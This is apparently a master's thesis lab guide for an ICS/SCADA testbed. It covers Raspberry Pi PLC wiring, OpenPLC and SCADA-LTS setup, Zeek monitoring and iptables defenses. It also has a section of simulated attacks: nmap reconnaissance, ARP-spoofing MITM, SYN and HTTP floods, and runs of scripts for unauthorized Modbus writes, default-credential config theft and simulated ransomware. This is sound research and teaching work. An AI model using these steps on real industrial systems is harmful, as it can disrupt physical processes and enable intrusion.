# Technical Documentation — Lab Testbed Configuration
## Master's thesis: Simulation and analysis of cyber-attacks against ICS/SCADA systems
**Radoslav Rusokanski | Rakovski National Defence College | 2026**

---

> **Purpose:** This document describes the configurations, wiring and scripts of the lab
> testbed exactly as implemented and tested on the physical equipment. It serves as a
> practical guide for building, starting and reproducing the testbed.

---

# SECTION 1 — HARDWARE WIRING

## 1.1 Lab network

```
RPi 4B (PLC simulator)   192.168.10.10
RPi 5  (SCADA server)    192.168.10.20
Kali Linux (attacker)    192.168.10.50  (Parallels, Bridged to USB Ethernet en7)
Mac (host)               192.168.10.100
```

**Switch:** all devices are cabled to a single switch.  
**Kali network setup in Bridged mode:**
```bash
sudo ip addr flush dev eth0
sudo ip addr add 192.168.10.50/24 dev eth0
sudo ip link set eth0 up
sudo ip route add 192.168.10.0/24 dev eth0 2>/dev/null
ping -c 2 192.168.10.10   # confirm connectivity
```

---

## 1.2 HC-SR04 — Ultrasonic sensor

### Breadboard wiring (block f-g-h-i-j, RIGHT block)

| Row | Component | Goes to |
|-----|-----------|---------|
| 20 | Red (VCC) from the sensor | — |
| 20 | Jumper → Pi **pin 2 (5V)** | RPi 4 |
| 22 | Green (TRIG) from the sensor | — |
| 22 | Jumper → Pi **pin 16 (GPIO23)** | RPi 4 |
| 24 | Blue (ECHO) from the sensor | — |
| 24→27 | Resistor **1 kΩ** | divider |
| 27→30 | Resistor **2.2 kΩ** | divider |
| 27 | Jumper → Pi **pin 13 (GPIO27)** | RPi 4 |
| 30 | Yellow (GND) from the sensor | — |
| 30 | Jumper → Pi **pin 14 (GND)** | RPi 4 |

> **Critical:** Row 30 must contain THREE elements: the lower leg of the 2.2kΩ resistor + GND from the sensor + the GND jumper to the Pi.  
> **The divider** 1kΩ+2.2kΩ drops the 5V ECHO signal to ≈3.4V — safe for the GPIO.  
> **Do NOT use the power rails** — they have breaks.

### Test:
```bash
sudo pkill -9 -f libgpiod_pulsein   # clean up before the test
python3 hcsr04_test.py
# Expected: TEST1=0, TEST2 → distance in cm
```

---

## 1.3 DHT22 — Temperature/Humidity

| Pin | Wiring |
|-----|--------|
| VCC | 3.3V (Pin 1) |
| DATA | GPIO4 (Pin 7) + 10kΩ pull-up to 3.3V |
| GND | GND (Pin 9) |

**Library:**
```python
import board
import adafruit_dht
dht = adafruit_dht.DHT22(board.D4)
temp = dht.temperature   # °C
hum  = dht.humidity      # %
```

> **Common problem:** `Unable to set line 4 to input` = a libgpiod_pulsein process was left over from a previous session.  
> **Fix:** `sudo pkill -9 -f libgpiod_pulsein`  
> **NEVER use Ctrl+Z** to stop the bridge — only **Ctrl+C**.

---

## 1.4 Relay module (SRD-05VDC-SL-C)

| Relay pin | Wiring |
|-----------|--------|
| IN (S) | GPIO17 (Pin 11) |
| VCC | 5V (Pin 2) |
| GND | GND (Pin 6) |

> **Active-low:** the relay switches on when the GPIO is LOW. `RELAY_ACTIVE_LOW = True` in the bridge.

---

## 1.5 LEDs

| LED | GPIO (BCM) | Pin | Resistor |
|-----|-----------|-----|----------|
| Green | **BCM 22** | Pin 15 | 220Ω |
| Red | **BCM 10** | Pin 19 | 220Ω |

> The LED wiring follows the table above and matches the full GPIO map in section 1.6.

---

## 1.6 Full GPIO map

| BCM | Physical pin | Component | Direction |
|-----|--------------|-----------|-----------|
| 4   | Pin 7  | DHT22 DATA | input |
| 10  | Pin 19 | Red LED | output |
| 17  | Pin 11 | Relay IN | output |
| 22  | Pin 15 | Green LED | output |
| 23  | Pin 16 | HC-SR04 TRIG | output |
| 27  | Pin 13 | HC-SR04 ECHO (through divider) | input |

---

# SECTION 2 — OPENPLC CONFIGURATION

## 2.1 Installation and startup

```bash
# OpenPLC Runtime v3 — RPi 4 (192.168.10.10:8080)
# User: openplc / openplc  ← CHANGE THE PASSWORD!

# If the systemd service fails (exit code 203):
chmod 644 ~/OpenPLC_v3/.env

# If port 8080 is busy:
sudo ss -tlnp | grep 8080           # find the PID
sudo kill -9 <PID>
cd ~/OpenPLC_v3 && bash start_openplc.sh

# If openplc_platform is wrong (Compiling for Windows):
echo "linux" > ~/OpenPLC_v3/webserver/scripts/openplc_platform
```

## 2.2 Critical settings

- **Hardware Layer → Blank** (mandatory — the bridge drives the GPIO)
- **Modbus server:** port 502, Unit ID 1
- **openplc_platform:** must be `linux` (not `win`)

## 2.3 pump_station.st — Working program

```pascal
PROGRAM pump_station
VAR
    tank_level   AT %QW0   : UINT;
    temperature  AT %QW1   : INT;
    humidity     AT %QW2   : UINT;
    pump_relay   AT %QX0.0 : BOOL;
    green_led    AT %QX0.1 : BOOL;
    red_led      AT %QX0.2 : BOOL;
END_VAR

(* Rung 1: valve at normal level *)
IF (tank_level > 15) AND (tank_level < 85) THEN
    pump_relay := TRUE;
ELSE
    pump_relay := FALSE;
END_IF;

(* Rung 2: alarm *)
IF (tank_level < 15) OR (tank_level > 85) OR (temperature > 550) THEN
    red_led := TRUE;
ELSE
    red_led := FALSE;
END_IF;

(* Rung 3: green = NOT alarm *)
green_led := NOT red_led;

END_PROGRAM

CONFIGURATION Config0
  RESOURCE Res0 ON PLC
    TASK Main(INTERVAL := T#50ms, PRIORITY := 0);
    PROGRAM Inst0 WITH Main : pump_station;
  END_RESOURCE
END_CONFIGURATION
```

> **MANDATORY:** Without the `CONFIGURATION Config0` block, compilation fails with `mv: cannot stat 'Config0.c'`.

---

## 2.4 Modbus registers — mapping

| Register | Address | Value | Written by | Read by |
|----------|---------|-------|------------|---------|
| %QW0 (HR0) | Holding reg 0 | level 0-100% | bridge | OpenPLC + SCADA |
| %QW1 (HR1) | Holding reg 1 | temperature ×10 | bridge | OpenPLC + SCADA |
| %QW2 (HR2) | Holding reg 2 | humidity ×10 | bridge | SCADA |
| %QX0.0 (Coil 0) | Coil 0 | relay | OpenPLC | bridge → GPIO17 |
| %QX0.1 (Coil 1) | Coil 1 | green LED | OpenPLC | bridge → GPIO22 |
| %QX0.2 (Coil 2) | Coil 2 | red LED | OpenPLC | bridge → GPIO10 |

> **Register choice:** Holding Registers (%QW) are used because the bridge must write into them; Input Registers (%IW) are read-only and do not allow writes.  
> **Scaling:** temperature and humidity × 10 (29.5 °C = 295 in the register; 550 = threshold value for 55 °C).

---

# SECTION 3 — MODBUS BRIDGE

## 3.1 Key configuration

```python
OPENPLC_HOST = "127.0.0.1"    # NOT 192.168.10.10 — the bridge is on the SAME Pi!
OPENPLC_PORT = 502
UNIT_ID      = 1

RELAY     = 17    # GPIO17 (Pin 11)
GREEN_LED = 22    # GPIO22 (Pin 15)
RED_LED   = 10    # GPIO10 (Pin 19)
TRIG      = 23    # GPIO23 (Pin 16)
ECHO      = 27    # GPIO27 (Pin 13)

RELAY_ACTIVE_LOW = True    # SRD-05VDC is active-low
TANK_EMPTY_CM    = 40.0    # → 0%
TANK_FULL_CM     = 4.0     # → 100%
POLL_SEC         = 1.0
```

## 3.2 Startup

```bash
# MANDATORY: release the OpenPLC GPIO hold:
# Hardware → Blank in the OpenPLC web UI

# Clear hanging processes:
sudo pkill -9 -f libgpiod_pulsein

# Run the bridge (WITHOUT sudo):
python3 modbus_bridge.py
# Expected: level=XX%  temp=XX.XC  hum=XX.X%  pump=True green=True red=False
```

## 3.3 Pymodbus version (3.13.1 — important!)

```python
# pymodbus 3.13.1 — the parameter is device_id=, NOT slave= or unit=
client.write_register(0, value, device_id=1)    # ✅
client.write_register(0, value, slave=1)         # ❌ error in 3.13
```

## 3.4 Common problems and fixes

| Problem | Cause | Fix |
|---------|-------|-----|
| `Unable to set line 4 to input` | Hanging libgpiod_pulsein | `sudo pkill -9 -f libgpiod_pulsein` |
| `ModbusIOException: No response` | Bridge connects to .10 instead of 127.0.0.1 | `OPENPLC_HOST = "127.0.0.1"` |
| `slave= unexpected keyword` | pymodbus 3.x | Change to `device_id=` |
| `Connection refused :502` | OpenPLC is not running or not started | Start PLC in the web UI + `bash start_openplc.sh` |
| `Address already in use :8080` | Old python3 process | `sudo kill -9 $(sudo ss -tlnp \| grep 8080 \| grep -oP 'pid=\K[0-9]+')` |
| `Compiling for Windows` | openplc_platform=win | `echo "linux" > ~/OpenPLC_v3/webserver/scripts/openplc_platform` |
| `mv: cannot stat 'Config0.c'` | Missing CONFIGURATION block | Add the block at the end of the .st program |

---

# SECTION 4 — SCADA-LTS CONFIGURATION

## 4.1 Data Source

```
URL:            http://192.168.10.20:8080/Scada-LTS  (admin/admin — CHANGE!)
Type:           Modbus IP Data Source
Host:           192.168.10.10
Port:           502
Transport:      TCP
Update period:  1 second
Timeout:        500 ms
Retries:        2
Max read bit count:      2000
Max read register count: 125
Max write register count: 120
```

> **"Check request data!" error:** fill in the three Max fields — the most common cause.

## 4.2 Data Points (6 points)

| Point | Range | Type | Offset | Slave ID | Settable | Multiplier |
|-------|-------|------|--------|----------|----------|-----------|
| tank_level | Holding register | 2-byte unsigned | 0 | 1 | yes | — |
| temperature | Holding register | 2-byte signed | 1 | 1 | yes | 0.1 |
| humidity | Holding register | 2-byte unsigned | 2 | 1 | no | 0.1 |
| pump_relay | Coil status | Binary | 0 | 1 | yes | — |
| green_led | Coil status | Binary | 1 | 1 | no | — |
| red_led | Coil status | Binary | 2 | 1 | no | — |

---

# SECTION 5 — ZEEK IDS CONFIGURATION

## 5.1 Installation (Zeek 8.2.0 from the OpenSUSE repo)

```bash
echo 'deb http://download.opensuse.org/repositories/security:/zeek/Debian_12/ /' \
  | sudo tee /etc/apt/sources.list.d/zeek.list
curl -fsSL https://download.opensuse.org/repositories/security:zeek/Debian_12/Release.key \
  | sudo gpg --dearmor -o /etc/apt/trusted.gpg.d/zeek.gpg
sudo apt update && sudo apt install zeek -y
```

## 5.2 Configuration for Modbus monitoring

```bash
# Interface
sudo sed -i 's/interface=.*/interface=eth0/' /opt/zeek/etc/node.cfg

# Load the Modbus protocol (correct paths for Zeek 8.2):
sudo tee -a /opt/zeek/share/zeek/site/local.zeek << 'EOF'
@load base/protocols/modbus
@load policy/protocols/modbus/track-memmap
EOF

# Deploy and start
sudo /opt/zeek/bin/zeekctl deploy
sudo /opt/zeek/bin/zeekctl status   # should read: running
```

## 5.3 Live monitoring

```bash
# Live Modbus traffic
sudo tail -f /opt/zeek/logs/current/modbus.log

# Unauthorized only (from Kali .50):
sudo tail -f /opt/zeek/logs/current/modbus.log | grep "192.168.10.50"
```

> **modbus.log format:** timestamp | conn_id | src_ip | src_port | dst_ip | dst_port | trans_id | unit | func_code | direction | data  
> **Observation:** Zeek detects Attack 5 (data collection) — it sees .50 alongside the legitimate .20.

---

# SECTION 6 — IPTABLES DEFENSE

## 6.1 Allowlist for Modbus port 502

```bash
# Flush previous rules
sudo iptables -F

# Allow localhost (bridge)
sudo iptables -A INPUT -s 127.0.0.1 -p tcp --dport 502 -j ACCEPT

# Allow SCADA only
sudo iptables -A INPUT -s 192.168.10.20 -p tcp --dport 502 -j ACCEPT

# Drop everything else to 502
sudo iptables -A INPUT -p tcp --dport 502 \
  -m comment --comment 'Block unauthorized Modbus' -j DROP

# Check
sudo iptables -L INPUT -n --line-numbers | grep 502
```

> **Important:** The bridge must use `OPENPLC_HOST = "127.0.0.1"`, otherwise it gets blocked too!

## 6.2 Verification

```bash
# From Kali — the attack should hang/time out:
python3 attack3_write.py   # should not go through

# Count of blocked packets:
sudo iptables -L INPUT -v -n | grep "Block"

# If Docker interferes with forwarding (for MITM):
sudo systemctl stop docker docker.socket
sudo iptables -F FORWARD
sudo iptables -P FORWARD ACCEPT
```

---

# SECTION 7 — SIMULATED ATTACKS

## Attack 1 — Network reconnaissance

```bash
# From Kali:
sudo nmap -sV -p 502,44818,102,8080 192.168.10.10
nmap --script modbus-discover -p 502 192.168.10.10
nmap --script modbus-discover --script-args='modbus-discover.aggressive=true' -p 502 192.168.10.10
```

**Result:** 502/tcp modbus, 102/tcp S7comm, 44818/tcp EtherNetIP, 246 Slave IDs respond.

---

## Attack 2 — MITM (requires Bridged networking)

```bash
# MANDATORY: stop Docker, flush iptables, enable forwarding
sudo systemctl stop docker docker.socket
sudo iptables -F FORWARD
sudo iptables -P FORWARD ACCEPT
sudo sysctl -w net.ipv4.conf.all.rp_filter=0
sudo sysctl -w net.ipv4.conf.eth0.rp_filter=0
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Capture
sudo tcpdump -i eth0 -w attack2_final.pcapng 'host 192.168.10.10 and host 192.168.10.20' &

# ARP poisoning (two terminals)
sudo arpspoof -i eth0 -t 192.168.10.10 192.168.10.20 &
sudo arpspoof -i eth0 -t 192.168.10.20 192.168.10.10 &

# Stop (IMPORTANT — restores ARP):
sudo pkill arpspoof
```

**Result:** 1428 Modbus packets with plaintext values (tank=86, temp=293, hum=371).  
> **Note (troubleshooting):** the Docker DOCKER-USER chain blocks IP forwarding — fix: `systemctl stop docker`.

---

## Attack 3 — Unauthorized Modbus write

```bash
python3 attack3_write.py
# [+] Connected without authentication to 192.168.10.10:502
# [+] Completed in 0.06 seconds
```

---

## Attack 4 — DoS on SCADA

```bash
# SYN flood (RPi 5 ksoftirqd → 98%):
sudo hping3 -S -p 8080 --flood 192.168.10.20   # ONLY 15-20 seconds!

# HTTP flood (SCADA UI broken):
ab -n 200000 -c 1000 http://192.168.10.20:8080/Scada-LTS/login.htm
```

> **Note:** against Tomcat 9 (NIO connector) the effective vector is a volumetric attack (SYN flood / HTTP flood) to exhaust resources.

---

## Attack 5 — Automated collection

```bash
python3 attack5_collect.py   # collects FC01+FC03 → process_profile.csv
# Detected in the Zeek modbus.log (see 192.168.10.50 in the log)
```

---

## Attack 6 — Config theft + Stealth

```bash
# Phase 1: theft with default credentials openplc/openplc
python3 attack6_phase1_steal.py
# → stolen_config/: plc_programs.html, plc_hardware.html, plc_settings.html

# Phase 2: stealth 16% (above the 15% threshold → no alarm)
python3 attack6_phase2_stealth.py stealth
# Contrast: 14% → alarm
python3 attack6_phase2_stealth.py alarm
```

> **Note (timing):** the bridge (1s) versus the attacker (0.2s). At a level of ~86% (>85%) the bridge sometimes wins and raises the alarm. For a clean demonstration, stop the bridge.

---

## Attack 7 — Ransomware simulation

```bash
python3 attack7_ransomware.py
# → .locked files on SCADA, RANSOM_NOTE.txt
# Effect: 4 seconds → HMI unavailable
```

---

# SECTION 8 — THRESHOLDS AND ALARMS

| Parameter | Low threshold | High threshold | In the register |
|-----------|---------------|----------------|-----------------|
| tank_level | < 15% | > 85% | direct |
| temperature | — | > 55°C | × 10 → > 550 |
| humidity | — | — | × 10 (SCADA only) |

**On alarm:** red_led=1, green_led=0, pump_relay=0 (if the level is outside 15-85%).  
**Important:** Temperature does NOT stop the pump — it only signals. The pump depends solely on the level.

---

# SECTION 9 — QUICK TESTBED STARTUP

```bash
# 1. RPi 4 — start OpenPLC
ssh pi@192.168.10.10
cd ~/OpenPLC_v3 && bash start_openplc.sh &
# → open http://192.168.10.10:8080 → Start PLC

# 2. RPi 4 — start the bridge
sudo pkill -9 -f libgpiod_pulsein   # clean up
python3 modbus_bridge.py            # Ctrl+C to stop (NOT Ctrl+Z!)

# 3. Check the data in SCADA
# http://192.168.10.20:8080/Scada-LTS → Watch List

# 4. Check Modbus directly
python3 -c "
from pymodbus.client import ModbusTcpClient as C
c=C('192.168.10.10',port=502); c.connect()
print('HR:', c.read_holding_registers(0,count=3,device_id=1).registers)
print('Coils:', c.read_coils(0,count=3,device_id=1).bits[:3])
c.close()
"

# 5. Start Zeek
sudo /opt/zeek/bin/zeekctl deploy
sudo /opt/zeek/bin/zeekctl status
sudo tail -f /opt/zeek/logs/current/modbus.log
```

---

# APPENDIX — QUICK TECHNICAL REFERENCE

**GPIO map (BCM):** DHT22 DATA=4 · Relay IN=17 · Green LED=22 · Red LED=10 · HC-SR04 TRIG=23 · HC-SR04 ECHO=27 (through divider).

**Modbus mapping:** level=%QW0 · temperature=%QW1 (×10) · humidity=%QW2 (×10) · relay=Coil0 · green LED=Coil1 · red LED=Coil2. Type: Holding Registers (writable).

**Thresholds:** level 15–85% · temperature > 55 °C (550 in the register). The pump depends solely on the level; temperature only signals.

**Key settings:**
- Bridge → `OPENPLC_HOST = "127.0.0.1"` (bridge and PLC are on one Pi).
- OpenPLC → `openplc_platform = linux`; Hardware Layer = **Blank**.
- Mandatory `CONFIGURATION Config0` block in the `.st` program.
- pymodbus 3.13.1 → parameter `device_id=` (not `slave=`/`unit=`).
- Relay SRD-05VDC → active-low (`RELAY_ACTIVE_LOW = True`).

---

*Document based on tests performed on the physical testbed: 04–05.07.2026*  
*Radoslav Rusokanski | Rakovski National Defence College*
